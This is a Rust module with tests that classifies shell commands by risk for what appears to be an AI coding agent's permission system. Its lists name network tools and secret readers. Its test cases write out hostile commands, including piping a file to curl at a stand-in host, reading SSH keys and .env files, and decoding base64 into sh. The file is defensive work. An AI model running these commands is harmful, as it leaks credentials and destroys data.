//! Shell command parsing and risk classification (POL-05..07).
//!
//! This is a small conservative lexer, not a shell. Anything it does not fully
//! understand is reported as `opaque`, which always leads to a question.

use caius_types::{Risk, secret::is_secret_path};

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CommandRisk {
    pub risk: Risk,
    pub parts: Vec<String>,
    pub opaque: bool,
    /// Files written with `>`; callers must check where they lead.
    pub redirects: Vec<String>,
    /// Needs the network, for example a package install.
    pub network: bool,
}

struct Lexed {
    /// Commands as word lists, with quotes removed.
    commands: Vec<Vec<String>>,
    redirects: Vec<String>,
    opaque: bool,
}

fn lex(src: &str) -> Lexed {
    let mut out = Lexed { commands: vec![vec![]], redirects: vec![], opaque: false };
    let mut word: Option<String> = None;
    let mut to_redirect = false;
    let mut it = src.chars().peekable();
    fn flush(word: &mut Option<String>, out: &mut Lexed, redirect: &mut bool) {
        if let Some(w) = word.take() {
            if std::mem::take(redirect) {
                out.redirects.push(w);
            } else if let Some(c) = out.commands.last_mut() {
                c.push(w);
            }
        }
    }
    while let Some(c) = it.next() {
        match c {
            '\\' => match it.next() {
                Some('\n') => {}
                Some(n) => word.get_or_insert_default().push(n),
                None => out.opaque = true,
            },
            '\'' => {
                let w = word.get_or_insert_default();
                loop {
                    match it.next() {
                        Some('\'') => break,
                        Some(n) => w.push(n),
                        None => {
                            out.opaque = true;
                            break;
                        }
                    }
                }
            }
            '"' => {
                let w = word.get_or_insert_default();
                loop {
                    match it.next() {
                        Some('"') => break,
                        Some('\\') => w.extend(it.next()),
                        Some('`') => out.opaque = true,
                        Some('$') => {
                            out.opaque |= matches!(it.peek(), Some('(' | '{'));
                            w.push('$');
                        }
                        Some(n) => w.push(n),
                        None => {
                            out.opaque = true;
                            break;
                        }
                    }
                }
            }
            '`' => out.opaque = true,
            '$' => {
                out.opaque |= matches!(it.peek(), Some('(' | '{' | '\'' | '"'));
                word.get_or_insert_default().push('$');
            }
            '(' | ')' | '{' | '}' => {
                // Subshells, functions and brace expansion.
                out.opaque = true;
                word.get_or_insert_default().push(c);
            }
            '#' if word.is_none() => {
                while it.peek().is_some_and(|n| *n != '\n') {
                    it.next();
                }
            }
            ';' | '\n' | '|' | '&' => {
                if c == '&' && it.peek() == Some(&'>') {
                    // `&> file`
                    flush(&mut word, &mut out, &mut to_redirect);
                    continue;
                }
                flush(&mut word, &mut out, &mut to_redirect);
                while it.peek().is_some_and(|n| matches!(n, '|' | '&' | ';')) {
                    it.next();
                }
                out.commands.push(vec![]);
            }
            '>' | '<' => {
                // `2>` style file descriptors are not words.
                if word.as_deref().is_some_and(|w| w.chars().all(|c| c.is_ascii_digit())) {
                    word = None;
                }
                flush(&mut word, &mut out, &mut to_redirect);
                if c == '<' && matches!(it.peek(), Some('<' | '(')) || c == '>' && it.peek() == Some(&'(') {
                    out.opaque = true;
                }
                if matches!(it.peek(), Some('>' | '|')) {
                    it.next();
                }
                if it.peek() == Some(&'&') {
                    // `2>&1` duplicates a descriptor; `>&file` writes a file.
                    it.next();
                    if it.peek().is_some_and(|n| n.is_ascii_digit() || *n == '-') {
                        it.next();
                        continue;
                    }
                }
                if c == '>' {
                    to_redirect = true;
                }
            }
            c if c.is_whitespace() => flush(&mut word, &mut out, &mut to_redirect),
            c => word.get_or_insert_default().push(c),
        }
    }
    flush(&mut word, &mut out, &mut to_redirect);
    out.opaque |= to_redirect;
    out.commands.retain(|c| !c.is_empty());
    out
}

/// Commands that print file contents.
const PRINTS: &[&str] = &[
    "cat",
    "head",
    "tail",
    "rg",
    "grep",
    "egrep",
    "fgrep",
    "less",
    "nl",
    "sort",
    "cut",
    "diff",
    "cmp",
    "jq",
    "get-content",
];

/// Could this wildcard match a credential file? `*.rs` cannot; `.e?v` and `*` can.
fn wild_secret(arg: &str) -> bool {
    let Some(i) = arg.rfind(['*', '?', ']']) else { return false };
    let tail = &arg[i + 1..];
    let name = arg.rsplit('/').next().unwrap_or(arg);
    !(tail.starts_with('.') && tail.len() > 1 && !name.starts_with(['.', '[', '?'])) || is_secret_path(tail)
}

/// Recursive or unfiltered searches read hidden files such as `.env`.
fn reads_hidden(name: &str, args: &[&str]) -> bool {
    let short = |c: &[char]| args.iter().any(|a| a.starts_with('-') && !a.starts_with("--") && a.contains(c));
    match name {
        "grep" | "egrep" | "fgrep" => short(&['r', 'R']) || args.iter().any(|a| a.contains("recursive")),
        "rg" => short(&['u', '.']) || args.iter().any(|a| matches!(*a, "--hidden" | "--no-ignore" | "--unrestricted")),
        _ => false,
    }
}

fn is_assignment(w: &str) -> bool {
    w.split_once('=').is_some_and(|(k, _)| {
        !k.is_empty()
            && k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
            && !k.starts_with(|c: char| c.is_ascii_digit())
    })
}

/// (risk, needs network, opaque) for one simple command.
fn one(words: &[String]) -> (Risk, bool, bool) {
    let mut w: Vec<&str> = words.iter().map(String::as_str).collect();
    let mut opaque = false;
    while w.first().is_some_and(|x| is_assignment(x)) {
        // Variables such as LD_PRELOAD or PATH change what runs.
        opaque |= ["PATH=", "LD_", "DYLD_", "BASH_ENV=", "ENV=", "IFS=", "GIT_", "EDITOR=", "PAGER="]
            .iter()
            .any(|p| w[0].starts_with(p));
        w.remove(0);
    }
    // Wrappers that run their argument.
    while let Some(first) = w.first() {
        let n = match *first {
            "time" | "nohup" | "command" | "builtin" | "exec" | "stdbuf" | "nice" | "rtk" | "!" => 1,
            "timeout" => 2,
            _ => break,
        };
        if w.get(1).is_some_and(|a| a.starts_with('-')) {
            return (Risk::Execute, false, true);
        }
        w.drain(..n.min(w.len()));
    }
    let Some(cmd) = w.first() else { return (Risk::Read, false, opaque) };
    if cmd.contains('$')
        || matches!(
            *cmd,
            "if" | "for" | "while" | "until" | "case" | "function" | "then" | "do" | "else" | "done" | "fi"
        )
    {
        return (Risk::Execute, false, true);
    }
    // A path such as ./ls is a project script, not the system tool.
    let system_path = !cmd.contains('/')
        || ["/bin/", "/usr/bin/", "/usr/local/bin/"]
            .iter()
            .any(|p| cmd.strip_prefix(p).is_some_and(|r| !r.contains('/')));
    let name = cmd.rsplit('/').next().unwrap_or(cmd).trim_end_matches(".exe").to_string();
    let args = &w[1..];
    let has = |x: &str| args.contains(&x);
    let sub = args.iter().find(|a| !a.starts_with('-')).copied().unwrap_or("");
    let base = if !system_path {
        (Risk::Execute, false, opaque)
    } else {
        let (r, net, op) = match name.as_str() {
            "sudo" | "su" | "doas" | "pkexec" | "rm" | "rmdir" | "shred" | "dd" | "truncate" | "kill" | "pkill"
            | "killall" | "shutdown" | "reboot" | "systemctl" | "chown" | "crontab" | "fdisk" | "parted" | "mount"
            | "umount" | "del" | "rd" | "remove-item" => (Risk::Destructive, false, false),
            n if n.starts_with("mkfs") => (Risk::Destructive, false, false),
            "eval" | "source" | "." | "xargs" | "parallel" | "alias" | "trap" | "set" | "base64" | "xxd" | "iex"
            | "invoke-expression" => (Risk::Execute, false, true),
            "sh" | "bash" | "zsh" | "dash" | "fish" | "ksh" | "pwsh" | "powershell" | "cmd" => {
                (Risk::Execute, false, true)
            }
            "env" | "printenv" | "export" | "declare" if args.iter().all(|a| a.starts_with('-')) => {
                (Risk::Secret, false, false)
            }
            "env" | "export" | "declare" => (Risk::Execute, false, true),
            "printenv" | "security" | "gpg" | "pass" | "secret-tool" => (Risk::Secret, false, false),
            "ssh" | "scp" | "sftp" | "rsync" | "ftp" | "telnet" | "nc" | "ncat" | "netcat" | "socat" | "curl"
            | "wget" | "http" | "https" | "gh" | "aws" | "gcloud" | "az" | "kubectl" | "helm" | "terraform" | "fly"
            | "vercel" | "netlify" | "heroku" | "dig" | "nslookup" | "ping" => (Risk::Outbound, true, false),
            "docker" | "podman" => match sub {
                "ps" | "images" | "logs" | "inspect" | "version" => (Risk::Read, false, false),
                "push" | "login" => (Risk::Outbound, true, false),
                _ => (Risk::Destructive, true, false),
            },
            "git" => git(args),
            "psql" | "mysql" | "sqlite3" | "mongosh" | "redis-cli" => {
                let text = args.join(" ").to_uppercase();
                let bad =
                    ["DROP ", "DELETE ", "TRUNCATE ", "ALTER ", "FLUSHALL", "UPDATE "].iter().any(|k| text.contains(k));
                (if bad { Risk::Destructive } else { Risk::Outbound }, true, false)
            }
            "find" => {
                if has("-delete") {
                    (Risk::Destructive, false, false)
                } else if args.iter().any(|a| {
                    a.starts_with("-exec") || a.starts_with("-ok") || a.starts_with("-fprint") || a.starts_with("-fls")
                }) {
                    (Risk::Execute, false, true)
                } else {
                    (Risk::Read, false, false)
                }
            }
            "rg" if args.iter().any(|a| a.starts_with("--pre")) => (Risk::Execute, false, true),
            "sort"
                if args.iter().any(|a| {
                    a.starts_with("-o") || a.starts_with("--output") || a.starts_with("--compress-program")
                }) =>
            {
                (Risk::Write, false, false)
            }
            "date" | "hostname" if !args.iter().all(|a| a.starts_with(['+', '-'])) || has("-s") => {
                (Risk::Destructive, false, false)
            }
            "ls" | "cat" | "head" | "tail" | "rg" | "grep" | "egrep" | "fgrep" | "wc" | "pwd" | "echo" | "printf"
            | "tree" | "file" | "stat" | "du" | "df" | "which" | "whoami" | "date" | "uname" | "sort" | "cut"
            | "tr" | "diff" | "cmp" | "basename" | "dirname" | "realpath" | "readlink" | "true" | "false" | "cd"
            | "test" | "[" | "sleep" | "jq" | "less" | "nl" | "sha256sum" | "md5sum" | "ps" | "id" | "hostname"
            | "dir" | "type" | "get-content" | "get-childitem" => (Risk::Read, false, false),
            "touch" | "mkdir" | "cp" | "mv" | "ln" | "tee" | "patch" | "chmod" | "sed" | "awk" | "gawk" | "perl"
            | "rustfmt" | "prettier" | "gofmt" | "black" => {
                let script = matches!(name.as_str(), "awk" | "gawk" | "perl");
                (
                    if script { Risk::Execute } else { Risk::Write },
                    false,
                    script || name == "sed" && args.iter().any(|a| a.contains("/e") || a.contains('w')) && !has("-n"),
                )
            }
            "cargo" | "npm" | "pnpm" | "yarn" | "bun" | "pip" | "pip3" | "uv" | "poetry" | "go" | "gem" | "bundle"
            | "brew" | "apt" | "apt-get" | "dnf" | "pacman" | "npx" | "bunx" | "deno" | "conda" | "mamba"
            | "rustup" => package(&name, sub, args),
            "make" | "cmake" | "ninja" | "just" | "gradle" | "mvn" | "pytest" | "tox" | "jest" | "vitest" | "tsc"
            | "eslint" | "ruff" | "mypy" | "rustc" | "gcc" | "clang" | "cc" | "g++" | "node" | "python" | "python3"
            | "ruby" | "java" | "javac" | "php" | "dotnet" | "swift" | "ctest" | "caius" => {
                let inline = args.iter().any(|a| matches!(*a, "-c" | "-e" | "--eval" | "-p" | "-"))
                    && matches!(name.as_str(), "node" | "python" | "python3" | "ruby" | "php" | "java");
                (Risk::Execute, false, inline)
            }
            // Unknown programs are not "known-safe": ask.
            _ => (Risk::Execute, false, true),
        };
        (r, net, op || opaque)
    };
    let secret = args
        .iter()
        .any(|a| is_secret_path(a.trim_start_matches(['@', '=']).rsplit(['=', ':']).next().unwrap_or(a)))
        || PRINTS.contains(&name.as_str()) && (args.iter().any(|a| wild_secret(a)) || reads_hidden(&name, args))
        || args.iter().any(|a| (a.contains("SECRET") || a.contains("TOKEN") || a.contains("_KEY")) && a.contains('$'));
    let risk = if secret { base.0.max(Risk::Secret) } else { base.0 };
    (risk, base.1, base.2)
}

fn git(args: &[&str]) -> (Risk, bool, bool) {
    // `-c key=value` can set aliases and hooks that run programs.
    if args.iter().any(|a| {
        *a == "-c"
            || a.starts_with("--config-env")
            || a.starts_with("--exec-path")
            || a.starts_with("--upload-pack")
            || a.starts_with("--ext-diff")
            || a.starts_with("--output")
    }) {
        return (Risk::Execute, false, true);
    }
    let mut it = args.iter().copied();
    let mut sub = "";
    while let Some(a) = it.next() {
        match a {
            "-C" | "--git-dir" | "--work-tree" => {
                it.next();
            }
            a if a.starts_with('-') => {}
            a => {
                sub = a;
                break;
            }
        }
    }
    let rest: Vec<&str> = it.collect();
    let has = |x: &str| rest.contains(&x);
    let force = rest.iter().any(|a| {
        *a == "--force"
            || *a == "--hard"
            || *a == "--delete"
            || (a.starts_with('-') && !a.starts_with("--") && a.contains(['f', 'D', 'd']))
    });
    match sub {
        "status" | "diff" | "log" | "show" | "blame" | "rev-parse" | "ls-files" | "describe" | "shortlog" | "grep"
        | "cat-file" | "ls-tree" | "" => (Risk::Read, false, false),
        "branch" | "tag" | "remote" | "stash" | "worktree" | "config"
            if rest.is_empty() || rest == ["list"] || rest == ["-v"] || rest == ["-a"] =>
        {
            (Risk::Read, false, false)
        }
        "reset" | "clean" | "restore" | "checkout" | "switch" | "rebase" | "gc" | "prune" | "reflog"
        | "filter-branch" | "update-ref" | "replace" => {
            let safe = matches!(sub, "checkout" | "switch") && (has("-b") || has("-c"))
                || sub == "restore" && has("--staged") && !has("--worktree")
                || sub == "clean" && has("-n");
            (if safe { Risk::Write } else { Risk::Destructive }, false, false)
        }
        "stash" if has("drop") || has("clear") => (Risk::Destructive, false, false),
        "worktree" | "branch" | "tag" if force || has("remove") => (Risk::Destructive, false, false),
        "push" | "fetch" | "pull" | "clone" | "ls-remote" | "submodule" | "remote" | "send-email" => {
            (if sub == "push" && force { Risk::Destructive } else { Risk::Outbound }, true, false)
        }
        "add" | "stash" | "branch" | "tag" | "mv" | "worktree" | "init" => (Risk::Write, false, false),
        // Commit and merge can run repository hooks.
        "commit" | "merge" | "cherry-pick" | "revert" | "apply" | "am" => (Risk::Execute, false, false),
        "rm" => (Risk::Destructive, false, false),
        _ => (Risk::Execute, false, true),
    }
}

fn package(name: &str, sub: &str, args: &[&str]) -> (Risk, bool, bool) {
    if args.iter().any(|a| matches!(*a, "--version" | "-V")) {
        return (Risk::Read, false, false);
    }
    match (name, sub) {
        (_, "publish" | "login" | "logout" | "yank" | "owner" | "unpublish" | "deploy") => {
            (Risk::Outbound, true, false)
        }
        ("apt" | "apt-get" | "dnf" | "pacman" | "brew", _) => (Risk::Destructive, true, false),
        ("npx" | "bunx", _) => (Risk::Outbound, true, false),
        (_, "uninstall" | "remove" | "clean") if name != "cargo" || sub == "uninstall" => {
            (Risk::Destructive, false, false)
        }
        (
            _,
            "add" | "install" | "i" | "ci" | "update" | "upgrade" | "fetch" | "download" | "sync" | "get" | "create"
            | "init" | "exec" | "dlx" | "x",
        ) if !(name == "cargo" && sub == "init") => (Risk::Outbound, true, false),
        (
            "cargo",
            "build" | "test" | "check" | "clippy" | "fmt" | "run" | "doc" | "bench" | "tree" | "metadata" | "nextest"
            | "init" | "new" | "remove" | "clean",
        ) => (Risk::Execute, false, false),
        ("npm" | "pnpm" | "yarn" | "bun", "test" | "run" | "build" | "lint" | "t" | "ls" | "start") => {
            (Risk::Execute, false, false)
        }
        ("go", "build" | "test" | "vet" | "run" | "fmt" | "list") => (Risk::Execute, false, false),
        ("pip" | "pip3", "list" | "show" | "freeze") => (Risk::Execute, false, false),
        ("uv" | "poetry" | "bundle" | "deno", "run" | "test" | "exec") => (Risk::Execute, false, false),
        ("yarn", "") => (Risk::Outbound, true, false),
        _ => (Risk::Execute, false, true),
    }
}

/// Classify a full command line; the highest risk of any part wins.
pub fn classify(command: &str) -> CommandRisk {
    let l = lex(command);
    let mut out = CommandRisk {
        risk: Risk::Read,
        parts: l.commands.iter().map(|c| c.join(" ")).collect(),
        opaque: l.opaque,
        network: false,
        redirects: l.redirects.clone(),
    };
    for c in &l.commands {
        let (r, net, op) = one(c);
        out.risk = out.risk.max(r);
        out.network |= net;
        out.opaque |= op;
    }
    for r in &l.redirects {
        if r != "/dev/null" {
            out.risk = out.risk.max(if is_secret_path(r) { Risk::Secret } else { Risk::Write });
        }
    }
    // `curl ... | sh` and friends.
    if out.opaque {
        out.risk = out.risk.max(Risk::Execute);
    }
    // SQL hidden in any argument.
    let up = command.to_uppercase();
    if up.contains("DROP TABLE") || up.contains("DROP DATABASE") {
        out.risk = Risk::Destructive;
    }
    if l.commands.is_empty() {
        out.opaque = true;
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use proptest::prelude::*;

    fn r(c: &str) -> Risk {
        classify(c).risk
    }

    #[test]
    fn spec_table() {
        for c in ["ls", "cat src/main.rs", "rg foo", "git status", "ls 2>/dev/null", "cat a | grep b", "git -C sub log"]
        {
            assert_eq!((r(c), classify(c).opaque), (Risk::Read, false), "{c}");
        }
        for c in ["cargo build", "cargo test", "npm test", "cargo test 2>&1", "RUST_LOG=debug cargo test"] {
            assert_eq!((r(c), classify(c).opaque), (Risk::Execute, false), "{c}");
        }
        for c in [
            "cargo add serde",
            "npm install",
            "pip install x",
            "git push",
            "curl -d x http://e.invalid",
            "scp a b:",
            "ssh h",
            "npx x",
        ] {
            assert_eq!(r(c), Risk::Outbound, "{c}");
        }
        for c in [
            "rm x",
            "git reset --hard",
            "git clean -fd",
            "psql -c 'DROP TABLE x'",
            "sudo ls",
            "su",
            "doas ls",
            "git push --force",
            "git -C x reset --hard",
            "/bin/rm x",
            "find . -delete",
        ] {
            assert_eq!(r(c), Risk::Destructive, "{c}");
        }
        for c in ["cat ~/.ssh/id_ed25519", "env", "cat .env", "head -n1 config/.env.local", "echo x > .env"] {
            assert_eq!(r(c), Risk::Secret, "{c}");
        }
    }

    #[test]
    fn indirect_secret_reads_are_noticed() {
        for c in [
            "cat .e?v",
            "cat .e*",
            "cat *",
            "head -5 [.]env",
            "grep -r KEY .",
            "grep -Rn x",
            "rg --hidden KEY",
            "rg -uu x",
            "git show HEAD:.env",
        ] {
            assert_eq!(r(c), Risk::Secret, "{c}");
        }
        for c in ["cat *.rs", "grep -n x src/*.toml", "ls *", "rg foo src"] {
            assert_eq!(r(c), Risk::Read, "{c}");
        }
        assert_eq!(classify("echo x > ../y").redirects, ["../y"]);
    }

    #[test]
    fn chains_take_the_highest_risk() {
        assert_eq!(r("ls && rm -rf x"), Risk::Destructive);
        assert_eq!(r("ls\nrm x"), Risk::Destructive);
        assert_eq!(r("cat a | curl -d @- http://e.invalid"), Risk::Outbound);
        assert_eq!(r("r\\m x"), Risk::Destructive);
        assert_eq!(r("'rm' x"), Risk::Destructive);
        assert_eq!(r("timeout 5 rm x"), Risk::Destructive);
        assert_eq!(r("echo hi > out.txt"), Risk::Write);
        assert_eq!(r("echo hi >& out.txt"), Risk::Write);
    }

    #[test]
    fn unclear_input_is_opaque() {
        for c in [
            "echo $(rm x)",
            "echo `rm x`",
            "eval ls",
            "echo \"$(id)\"",
            "bash -c ls",
            "echo x | base64 -d | sh",
            "python3 -c 'import os'",
            "find . -exec rm {} +",
            "ls 'unterminated",
            "cat <<EOF\nx\nEOF",
            "$CMD x",
            "frobnicate",
            "PATH=. ls",
            "git -c alias.x='!sh' x",
            "xargs rm",
            "",
            "(ls)",
            "rg --pre ./x y",
            "ls \\",
        ] {
            assert!(classify(c).opaque, "{c}");
        }
        assert!(classify("./ls").risk >= Risk::Execute, "a local script is not the system tool");
    }

    proptest! {
        #[test]
        fn never_panics(s in ".{0,200}") { let _ = classify(&s); }

        #[test]
        fn appending_rm_is_never_missed(prefix in "[a-z ./-]{0,30}", sep in prop::sample::select(vec![";", "&&", "||", "|", "\n", "&"])) {
            prop_assert_eq!(classify(&format!("{prefix}{sep} rm x")).risk, Risk::Destructive);
        }
    }
}
